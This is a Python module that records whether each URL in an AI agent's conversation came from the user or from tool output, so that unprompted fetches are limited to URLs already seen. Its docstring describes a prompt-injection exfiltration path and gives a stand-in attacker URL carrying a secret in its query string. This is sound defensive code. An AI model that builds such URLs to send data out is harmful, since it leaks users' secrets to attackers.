# SPDX-License-Identifier: MIT
"""Where each URL in the conversation came from.

``web_fetch`` runs without asking only on URLs that appeared in the
conversation, as Anthropic's server-side ``web_fetch`` does: a model steered
by injected text cannot then send data out by building a URL of its own
(``https://evil.example/?q=<secret>``). URLs the user typed are fetched
as given; URLs from tool results (search results, pages, files) also obey
robots.txt, as in the MCP reference fetch server.
"""

from __future__ import annotations

import re
from typing import Literal
from urllib.parse import urlsplit, urlunsplit

Source = Literal["user", "tool"]
URL = re.compile(r"https?://[^\s<>\"'`]+", re.IGNORECASE)
TRAILING = ".,;:!?*'\""
PAIRS = {")": "(", "]": "[", "}": "{"}


def normalize(url: str) -> str:
    """Comparable form: lower-case scheme and host, no fragment, ``/`` for an empty path."""
    parts = urlsplit(url.strip())
    return urlunsplit(
        (parts.scheme.lower(), parts.netloc.lower(), parts.path or "/", parts.query, "")
    )


def find(text: str) -> list[str]:
    """http(s) URLs in free text, without trailing punctuation."""
    found = []
    for match in URL.finditer(text):
        url = match.group(0)
        while url:
            url = url.rstrip(TRAILING)
            close = url[-1:]
            # "(see https://x.org/a)" drops ")", ".../Python_(language)" keeps it.
            if close in PAIRS and url.count(close) > url.count(PAIRS[close]):
                url = url[:-1]
                continue
            break
        found.append(url)
    return found


class UrlLedger:
    def __init__(self) -> None:
        self._seen: dict[str, Source] = {}

    def note(self, text: str, source: Source) -> None:
        for url in find(text):
            key = normalize(url)
            if self._seen.get(key) != "user":  # what the user typed stays "user"
                self._seen[key] = source

    def source(self, url: str) -> Source | None:
        return self._seen.get(normalize(url))
